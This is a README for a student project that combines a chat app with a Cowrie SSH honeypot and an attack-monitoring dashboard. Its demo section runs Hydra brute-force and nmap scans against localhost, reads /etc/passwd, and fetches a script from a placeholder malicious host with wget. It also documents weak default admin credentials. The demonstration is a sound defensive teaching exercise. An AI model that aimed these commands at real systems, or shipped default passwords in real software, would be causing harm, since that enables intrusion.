# 🛡️ Real-Time Chat Application with Honeypot-Based Attack Monitoring

A full-stack final-year project combining a **real-time web chat application** with a live **Cowrie SSH honeypot** and a professional-grade **admin security dashboard**.

---

## 📁 Project Structure

```
honeypot/
├── cowrie/                    # Cowrie SSH Honeypot
│   ├── cowrie-env/            # Python virtual environment
│   ├── etc/
│   │   ├── cowrie.cfg         # Honeypot configuration
│   │   └── userdb.txt         # Allowed attacker credentials
│   └── var/log/cowrie/
│       ├── cowrie.log         # Plain text logs
│       └── cowrie.json        # JSON logs (parsed by dashboard)
├── public/                    # Frontend (HTML/CSS/JS)
│   ├── login.html             # Unified login (redirects by role)
│   ├── register.html          # User registration
│   ├── chat.html              # Real-time chat (users only)
│   ├── admin.html             # HoneyGuard dashboard (admin only)
│   └── css/style.css
├── server/                    # Node.js Backend
│   ├── index.js               # Express + Socket.IO entry point
│   ├── models/
│   │   ├── User.js            # User schema (role: user/admin)
│   │   └── Message.js         # Chat message schema
│   ├── routes/
│   │   ├── auth.js            # Register / Login (JWT)
│   │   ├── chat.js            # Users list + message history
│   │   └── honeypot.js        # Attack log parser + block API
│   └── socket/
│       └── index.js           # Socket.IO real-time events
├── passwords.txt              # Password list for attack demo
├── package.json
└── .env                       # Environment variables
```

---

## ⚙️ Prerequisites

Make sure these are installed before running the project:

| Tool | Version | Install |
|------|---------|---------|
| Node.js | v18+ | `https://nodejs.org` |
| MongoDB | v7.0 | See Step 1 below |
| Python | v3.10+ | Pre-installed on Ubuntu |
| Hydra | Any | `sudo apt install hydra -y` |
| Nmap | Any | `sudo apt install nmap -y` |

---

## 🚀 How to Run the Project

### Step 1 — Start MongoDB

```bash
sudo systemctl start mongod
sudo systemctl enable mongod
```

To verify MongoDB is running:
```bash
sudo systemctl status mongod
```

---

### Step 2 — Install Node.js Dependencies

```bash
cd ~/Desktop/honeypot
npm install
```

---

### Step 3 — Start the Cowrie Honeypot

```bash
cd ~/Desktop/honeypot/cowrie
source cowrie-env/bin/activate
cowrie start
```

> Cowrie will listen on **port 2222** (fake SSH server).

To check if Cowrie is running:
```bash
cowrie status
```

To stop Cowrie:
```bash
cowrie stop
```

---

### Step 4 — Start the Node.js Web Server

Open a **new terminal**, then:

```bash
cd ~/Desktop/honeypot
node server/index.js
```

You should see:
```
Server running on port 3000
MongoDB connected
Admin account already exists
```

---

### Step 5 — Open the Application in Browser

```
http://localhost:3000
```

---

## 🔐 Login Credentials

### Admin (Honeypot Dashboard)
| Field | Value |
|-------|-------|
| Username | `admin` |
| Password | `admin123` |
| Redirects to | `/admin.html` |

### Regular Users
Register at `http://localhost:3000/register.html`
- All registered accounts are regular users
- Redirects to `/chat.html` after login

---

## 🎯 How to Simulate Attacks (Demo)

### 1. Port Scan with Nmap
```bash
nmap -sV -p 2222 localhost
```

### 2. Brute-Force Attack with Hydra

First, ensure your password list exists:
```bash
cat passwords.txt
# Should contain: 123456, password, admin123, root, qwerty, qwerty@123
```

**Attack as root:**
```bash
hydra -l root -P passwords.txt ssh://localhost:2222
```

**Attack as tinku (with real password in list):**
```bash
hydra -l tinku -P passwords.txt ssh://localhost:2222
```

### 3. Manual SSH Login (simulating a hacker inside)
```bash
ssh -p 2222 root@localhost
# Password: password (or any password)
```

Once inside the honeypot, run:
```bash
whoami
uname -a
cat /etc/passwd
wget http://malicious-site.com/malware.sh
```

---

## 📊 Viewing the Attack Dashboard

Go to **http://localhost:3000/admin.html** (login as admin first).

The dashboard shows:
- 🎯 **Total Attacks** recorded
- 👤 **Unique Attacker IPs**
- 🔗 **Total Sessions** intercepted
- 🟢 **Active Sessions**
- 🚫 **Blocked IPs**

### Clickable Features:
- Click any **Attack Type** → See all events of that type in a slide-in panel
- Click any **Attacker IP** → See the full activity timeline for that IP
- Click **📋 Details** → Deep dive into IP activity + Block/Unblock button
- Click **🛑 Block** → Instantly mark an IP as blocked
- Click **⏹ Stop Monitoring** → Pause/resume the live feed

---

## 🌐 API Endpoints

| Method | Endpoint | Description |
|--------|----------|-------------|
| `POST` | `/api/register` | Register a new user |
| `POST` | `/api/login` | Login (returns JWT + role) |
| `GET` | `/api/users` | Get all chat users |
| `GET` | `/api/messages/:userId` | Get chat history |
| `GET` | `/api/attacks` | Get all honeypot attack data |
| `POST` | `/api/block-ip` | Block an attacker IP |
| `POST` | `/api/unblock-ip` | Unblock an IP |
| `GET` | `/api/blocked-ips` | List all blocked IPs |

---

## 🛑 Stopping the Project

### Stop the Node.js server
Press `Ctrl + C` in the terminal running `node server/index.js`, or:
```bash
killall node
```

### Stop Cowrie
```bash
cd ~/Desktop/honeypot/cowrie
source cowrie-env/bin/activate
cowrie stop
```

### Stop MongoDB
```bash
sudo systemctl stop mongod
```

---

## 🧰 Tech Stack

| Layer | Technology |
|-------|-----------|
| Backend | Node.js + Express |
| Real-time | Socket.IO (WebSockets) |
| Database | MongoDB (Mongoose) |
| Auth | JWT + bcryptjs |
| Frontend | HTML5 + CSS3 + JavaScript |
| Honeypot | Cowrie (SSH/Telnet) |
| Attack Tools | Nmap, Hydra |

---

## 📋 Quick Start (All Commands at Once)

```bash
# Terminal 1 — Start MongoDB
sudo systemctl start mongod

# Terminal 2 — Start Cowrie Honeypot
cd ~/Desktop/honeypot/cowrie
source cowrie-env/bin/activate && cowrie start

# Terminal 3 — Start Web Server
cd ~/Desktop/honeypot
node server/index.js

# Open browser
xdg-open http://localhost:3000
```

---

## 🔬 Demo Script for Project Guide

```bash
# Step 1: Show the chat app working (register 2 users, send messages)
xdg-open http://localhost:3000/register.html

# Step 2: Open Admin Dashboard
# Login: admin / admin123

# Step 3: Run Hydra brute force attack
hydra -l tinku -P passwords.txt ssh://localhost:2222

# Step 4: Watch the dashboard update live at:
xdg-open http://localhost:3000/admin.html

# Step 5: Click "Brute Force" or "Credential Compromise" in the left panel
# Step 6: Click the IP to view full attacker timeline
# Step 7: Click Block to demonstrate response capability
```

---

## 👨‍💻 Project By

**Final Year B.Tech / MCA Project**  
Real-Time Web-Based Chat Application with Honeypot-Based Attack Monitoring System

---
